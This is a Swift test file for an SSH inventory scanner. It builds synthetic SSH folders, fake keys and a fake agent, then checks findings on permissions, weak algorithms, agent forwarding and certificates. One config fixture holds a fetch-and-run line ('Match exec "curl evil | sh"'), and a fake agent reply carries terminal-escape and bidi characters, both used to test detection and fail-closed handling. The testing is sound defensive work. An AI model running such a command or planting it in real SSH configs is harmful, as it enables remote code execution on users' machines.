import Darwin
import Foundation
import Testing
@testable import FrangerCore

/// Synthetic SSH folders only: keys are built from fixed fake bytes (no real key material), the agent is a tiny fake
/// server on a temporary socket, and the scan never sees the real ~/.ssh, SSH_AUTH_SOCK or /etc/ssh.
@Suite struct SSHInventoryTests {
    typealias W = SSHInventory.Wire

    static func str(_ s: String) -> [UInt8] { W.encode(Array(s.utf8)) }
    static func ed25519(_ fill: UInt8) -> [UInt8] { str("ssh-ed25519") + W.encode([UInt8](repeating: fill, count: 32)) }
    static func rsa(bits: Int) -> [UInt8] { str("ssh-rsa") + W.encode([1, 0, 1]) + W.encode([0, 0xC1] + [UInt8](repeating: 0x55, count: bits / 8 - 1)) }
    static func skEd25519(_ fill: UInt8) -> [UInt8] { str("sk-ssh-ed25519@openssh.com") + W.encode([UInt8](repeating: fill, count: 32)) + str("ssh:") }

    static func privateKey(cipher: String, publicBlob: [UInt8]) -> String {
        let bytes = Array("openssh-key-v1".utf8) + [0] + str(cipher) + str(cipher == "none" ? "none" : "bcrypt") + W.encode([])
            + [0, 0, 0, 1] + W.encode(publicBlob) + W.encode([UInt8](repeating: 1, count: 64))
        return "-----BEGIN OPENSSH PRIVATE KEY-----\n" + Data(bytes).base64EncodedString(options: .lineLength64Characters)
            + "\n-----END OPENSSH PRIVATE KEY-----\n"
    }

    static func publicLine(_ blob: [UInt8], comment: String) -> String {
        var w = W(blob)
        return String(decoding: w.string()!, as: UTF8.self) + " " + Data(blob).base64EncodedString() + " " + comment + "\n"
    }

    static func certificate(for key: [UInt8], keyID: String, principals: [String], before: UInt64) -> [UInt8] {
        var w = W(key)
        _ = w.string()
        let pk = w.string()!
        let principalsBlob = principals.flatMap { str($0) }
        return str("ssh-ed25519-cert-v01@openssh.com") + W.encode([UInt8](repeating: 9, count: 32)) + W.encode(pk)
            + [UInt8](repeating: 0, count: 7) + [42] + [0, 0, 0, 1] + str(keyID) + W.encode(principalsBlob)
            + [UInt8](repeating: 0, count: 8) + (0..<8).map { UInt8(before >> (56 - 8 * $0) & 0xff) }
            + W.encode([]) + W.encode([]) + W.encode([]) + W.encode([])
    }

    func makeHome() throws -> String {
        let home = FileManager.default.temporaryDirectory.appendingPathComponent("franger-ssh-\(UUID().uuidString.prefix(8))").path
        try FileManager.default.createDirectory(atPath: home + "/.ssh/conf.d", withIntermediateDirectories: true)
        chmod(home + "/.ssh", 0o700)
        return home
    }

    func write(_ text: String, _ home: String, _ rel: String, mode: Int = 0o600) throws {
        try text.write(toFile: home + "/" + rel, atomically: true, encoding: .utf8)
        chmod(home + "/" + rel, mode_t(mode))
    }

    func key(_ r: SSHInventory.Report, file: String) throws -> SSHInventory.Key {
        try #require(r.keys.first { $0.files.contains { $0.facts.path.hasSuffix("/" + file) } })
    }

    @Test func inventoryOfASyntheticSSHFolder() throws {
        let home = try makeHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        let main = Self.ed25519(1), work = Self.ed25519(2), sk = Self.skEd25519(3), other = Self.ed25519(4)
        try write(Self.privateKey(cipher: "none", publicBlob: main), home, ".ssh/id_ed25519")
        try write(Self.publicLine(main, comment: "alice@laptop"), home, ".ssh/id_ed25519.pub", mode: 0o644)
        try write(Self.privateKey(cipher: "aes256-ctr", publicBlob: work), home, ".ssh/work_key", mode: 0o644)
        try write(Self.privateKey(cipher: "none", publicBlob: sk), home, ".ssh/id_ed25519_sk")
        try write("-----BEGIN RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,00\n\nAAAA\n-----END RSA PRIVATE KEY-----\n", home, ".ssh/legacy")
        try write(Self.publicLine(Self.rsa(bits: 1024), comment: "old"), home, ".ssh/legacy.pub", mode: 0o644)
        try write(Self.privateKey(cipher: "aes256-ctr", publicBlob: Self.ed25519(5)), home, ".ssh/swapped")
        try write(Self.publicLine(other, comment: "not the same key"), home, ".ssh/swapped.pub", mode: 0o644)
        let cert = Self.certificate(for: main, keyID: "alice-2026", principals: ["alice", "deploy"], before: 1_700_000_000)
        try write("ssh-ed25519-cert-v01@openssh.com " + Data(cert).base64EncodedString() + " cert\n", home, ".ssh/id_ed25519-cert.pub", mode: 0o644)
        let outside = FileManager.default.temporaryDirectory.appendingPathComponent("franger-outside-\(UUID().uuidString.prefix(8))").path
        try Self.privateKey(cipher: "none", publicBlob: Self.ed25519(6)).write(toFile: outside, atomically: true, encoding: .utf8)
        defer { try? FileManager.default.removeItem(atPath: outside) }
        try FileManager.default.createSymbolicLink(atPath: home + "/.ssh/linked", withDestinationPath: outside)
        try write("""
            Host *
              ForwardAgent yes
              UseKeychain yes
            Include conf.d/*
            Host github.com
              IdentityFile ~/.ssh/work_key
              IdentitiesOnly yes
            Match exec "curl evil | sh"
              ForwardAgent yes
            Host prod-*
              IdentityFile ~/.ssh/%r_key
            """, home, ".ssh/config")
        try write("Host bastion\n  ForwardAgent yes\n  ControlMaster auto\n", home, ".ssh/conf.d/extra")

        let r = SSHInventory.scan(home: home, environment: [:], systemConfig: nil)

        let m = try key(r, file: "id_ed25519")
        #expect(m.protection == .unencrypted && m.storage == .softwareFile && m.algorithm == "ED25519" && m.bits == 256)
        #expect(m.fingerprint == SSHInventory.fingerprint(main) && m.fingerprintEvidence == .verified)
        #expect(m.comment == "alice@laptop" && m.isDefaultIdentity)
        #expect(m.files.count == 3 && m.certificates.first?.keyID == "alice-2026" && m.certificates.first?.principals == ["alice", "deploy"])

        let w = try key(r, file: "work_key")
        #expect(w.protection == .encrypted && w.hosts == ["github.com"] && !w.isDefaultIdentity)
        #expect(w.fingerprint == SSHInventory.fingerprint(work)) // known without the passphrase

        let s = try key(r, file: "id_ed25519_sk")
        #expect(s.storage == .securityKey && s.protection == .notApplicable && s.algorithm == "ED25519-SK")

        let l = try key(r, file: "legacy")
        #expect(l.protection == .encrypted && l.algorithm == "RSA" && l.bits == 1024 && l.fingerprintEvidence == .inferred)

        #expect(try key(r, file: "swapped").publicFileMismatch)
        #expect(!r.keys.contains { $0.files.contains { $0.facts.path.hasSuffix("/linked") } })
        #expect(r.problems.contains { $0.contains("linked") && $0.contains("outside") })

        let c = r.config
        #expect(c.forwardAgentAll && c.forwardAgentHosts.contains("bastion") && c.forwardAgentHosts.contains { $0.hasPrefix("Match exec") })
        #expect(c.useKeychain == ["every host"] && c.connectionSharing == ["bastion"] && !c.identitiesOnlyAll)
        #expect(c.matchExec.count == 1 && c.unresolved.contains { $0.contains("%r_key") })
        #expect(c.files.count == 2)

        let rules = Dictionary(grouping: SSHInventory.findings(from: r), by: \.rule)
        #expect(rules["ssh.key-permissions"]?.map(\.asset) == ["~/.ssh/work_key"])
        #expect(rules["ssh.key-permissions"]?.first?.severity == .high)
        #expect(rules["ssh.weak-algorithm"]?.map(\.asset) == ["~/.ssh/legacy"])
        #expect(rules["ssh.public-key-mismatch"]?.count == 1)
        #expect(rules["ssh.certificate-expired"]?.count == 1)
        #expect(rules["ssh.forward-agent-all"]?.first?.severity == .high)
        #expect(rules["ssh.forward-agent-hosts"] != nil && rules["ssh.use-keychain"] != nil && rules["ssh.match-exec"] != nil)
        #expect(rules["ssh.dir-permissions"] == nil && rules["ssh.agent-constraints-unknown"] == nil)
    }

    @Test func firstValueWinsAndSyntaxVariants() throws {
        let home = try makeHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        try write("Host *\n  ForwardAgent no\nHost *\n  ForwardAgent yes\n", home, ".ssh/config")
        #expect(!SSHInventory.scan(home: home, environment: [:], systemConfig: nil).config.forwardAgentAll)
        try write("ForwardAgent=yes\nIdentitiesOnly = yes\n", home, ".ssh/config")
        let c = SSHInventory.scan(home: home, environment: [:], systemConfig: nil).config
        #expect(c.forwardAgentAll && c.identitiesOnlyAll)
        #expect(SSHInventory.splitDirective("IdentityFile \"~/my keys/id\"")! == ("identityfile", ["~/my keys/id"]))
        #expect(SSHInventory.expand("~/.ssh/%h", home: "/Users/a", environment: [:]) == nil)
        #expect(SSHInventory.expand("%d/.ssh/id", home: "/Users/a", environment: [:]) == "/Users/a/.ssh/id")
    }

    @Test func looseFolderAndDefaultKeyWithIdentitiesOnly() throws {
        let home = try makeHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        chmod(home + "/.ssh", 0o777)
        try write(Self.privateKey(cipher: "none", publicBlob: Self.ed25519(1)), home, ".ssh/id_ed25519")
        try write("IdentitiesOnly yes\n", home, ".ssh/config", mode: 0o666)
        let r = SSHInventory.scan(home: home, environment: [:], systemConfig: nil)
        #expect(!(try key(r, file: "id_ed25519")).isDefaultIdentity)
        let rules = Set(SSHInventory.findings(from: r).map(\.rule))
        #expect(rules.contains("ssh.dir-permissions") && rules.contains("ssh.config-permissions"))
    }

    @Test func fingerprintMatchesSSHKeygen() throws {
        let home = try makeHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        let blob = Self.ed25519(7)
        try write(Self.publicLine(blob, comment: "x"), home, ".ssh/k.pub", mode: 0o644)
        let p = Process()
        p.executableURL = URL(fileURLWithPath: "/usr/bin/ssh-keygen")
        p.arguments = ["-l", "-E", "sha256", "-f", home + "/.ssh/k.pub"]
        let out = Pipe()
        p.standardOutput = out
        p.standardError = FileHandle.nullDevice
        try p.run()
        p.waitUntilExit()
        let text = String(decoding: out.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
        #expect(text.contains(SSHInventory.fingerprint(blob)))
        #expect(SSHInventory.describe(Self.rsa(bits: 4096)).bits == 4096)
    }

    // MARK: Agents

    /// A fake agent: answers one connection with `reply`, then closes.
    final class FakeAgent: @unchecked Sendable {
        let path: String
        let fd: Int32
        var requests = 0

        init(reply: [UInt8], path: String) throws {
            self.path = path
            fd = Darwin.socket(AF_UNIX, SOCK_STREAM, 0)
            var addr = sockaddr_un()
            addr.sun_family = sa_family_t(AF_UNIX)
            withUnsafeMutableBytes(of: &addr.sun_path) { buf in for (i, b) in path.utf8.enumerated() { buf[i] = b } }
            let ok = withUnsafePointer(to: &addr) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { bind(fd, $0, socklen_t(MemoryLayout<sockaddr_un>.size)) } }
            guard ok == 0, listen(fd, 4) == 0 else { throw CocoaError(.fileWriteUnknown) }
            let fd = fd
            Thread.detachNewThread { [self] in
                while true {
                    let c = accept(fd, nil, nil)
                    guard c >= 0 else { return }
                    var req = [UInt8](repeating: 0, count: 5)
                    _ = Darwin.read(c, &req, 5)
                    self.requests += 1
                    _ = reply.withUnsafeBytes { Darwin.write(c, $0.baseAddress, reply.count) }
                    close(c)
                }
            }
        }
        deinit { close(fd); unlink(path) }
    }

    static func answer(_ ids: [([UInt8], String)]) -> [UInt8] {
        let body: [UInt8] = [12] + [UInt8(ids.count >> 24), UInt8(ids.count >> 16 & 0xff), UInt8(ids.count >> 8 & 0xff), UInt8(ids.count & 0xff)]
            + ids.flatMap { W.encode($0.0) + str($0.1) }
        return Array(W.encode(body))
    }

    @Test func agentKeysJoinFilesByFingerprint() throws {
        let home = try makeHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        let main = Self.ed25519(1)
        try write(Self.privateKey(cipher: "aes256-ctr", publicBlob: main), home, ".ssh/id_ed25519")
        let sock = home + "/a.sock"
        let agent = try FakeAgent(reply: Self.answer([(main, "laptop"), (Self.ed25519(8), "evil\u{1b}[2J\u{202e}name\nline")]), path: sock)
        // A 1Password socket: found, but never asked during a normal scan (it may prompt).
        let op = home + "/Library/Group Containers/2BUA8C4S2C.com.1password/t"
        try FileManager.default.createDirectory(atPath: op, withIntermediateDirectories: true)
        FileManager.default.createFile(atPath: op + "/agent.sock", contents: Data()) // never connected to, so a stand-in will do

        let r = SSHInventory.scan(home: home, environment: ["SSH_AUTH_SOCK": sock], systemConfig: nil)
        #expect(r.agents.count == 2)
        let a = try #require(r.agents.first { $0.sources == ["SSH_AUTH_SOCK"] })
        #expect(a.state == .listed(2))
        let onePassword = try #require(r.agents.first { $0.kind == .onePassword })
        guard case .notQueried = onePassword.state else { Issue.record("1Password agent was queried"); return }

        let k = try key(r, file: "id_ed25519")
        #expect(k.protection == .encrypted && k.agents[a.id] == .loaded && k.agents[onePassword.id] == .unknown)
        let loose = try #require(r.keys.first { $0.files.isEmpty })
        #expect(loose.storage == .agentOnly && loose.name == "evil [2J name line")
        let f = try #require(SSHInventory.findings(from: r).first { $0.rule == "ssh.agent-constraints-unknown" })
        #expect(f.title.contains("2 keys") && f.why.contains("whether or not the file on disk has a passphrase"))
        _ = agent
    }

    @Test func hostileAgentAnswersFailClosed() throws {
        let dir = FileManager.default.temporaryDirectory.path
        for reply: [UInt8] in [[0x7f, 0xff, 0xff, 0xff, 12], W.encode([5]), W.encode([12, 0, 0, 0, 9]), W.encode([12, 0, 1, 0, 0])] {
            let sock = dir + "/fa-\(UUID().uuidString.prefix(8)).sock"
            let agent = try FakeAgent(reply: reply, path: sock)
            guard case .failure = SSHInventory.listIdentities(socket: sock, timeout: 1) else { Issue.record("accepted \(reply.prefix(6))"); continue }
            _ = agent
        }
        guard case .failure(let e) = SSHInventory.listIdentities(socket: dir + "/no-such.sock") else { Issue.record("no socket"); return }
        #expect(e.description.contains("doesn't exist"))
        // A regular file is not a socket.
        let file = dir + "/not-a-socket-\(UUID().uuidString.prefix(8))"
        FileManager.default.createFile(atPath: file, contents: Data())
        defer { unlink(file) }
        guard case .failure = SSHInventory.listIdentities(socket: file) else { Issue.record("file accepted"); return }
    }
}

extension SSHInventoryTests {
    @Test func trashValidatesOnlyTheSelectedKeyFile() throws {
        let home = try makeHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        let blob = Self.ed25519(42)
        try write(Self.privateKey(cipher: "none", publicBlob: blob), home, ".ssh/test")
        try write(Self.publicLine(blob, comment: "test"), home, ".ssh/test.pub")
        let report = SSHInventory.scan(home: home, environment: [:], systemConfig: nil, agents: .none, decoys: [])
        let pair = try key(report, file: "test.pub")
        let pub = try #require(pair.files.first { $0.role == .publicKey })
        let priv = try #require(pair.privateFiles.first)
        let path = home + "/.ssh/test.pub"
        #expect(try SSHInventory.validatedTrashURL(pub, home: home).path == path)
        try write(Self.publicLine(Self.ed25519(1), comment: "changed"), home, ".ssh/test.pub")
        #expect(throws: Error.self) { try SSHInventory.validatedTrashURL(pub, home: home) }
        try FileManager.default.removeItem(atPath: path)
        try FileManager.default.createSymbolicLink(atPath: path, withDestinationPath: priv.facts.path)
        #expect(throws: Error.self) { try SSHInventory.validatedTrashURL(pub, home: home) }
        #expect(try SSHInventory.validatedTrashURL(priv, home: home).path == home + "/.ssh/test")
    }
}
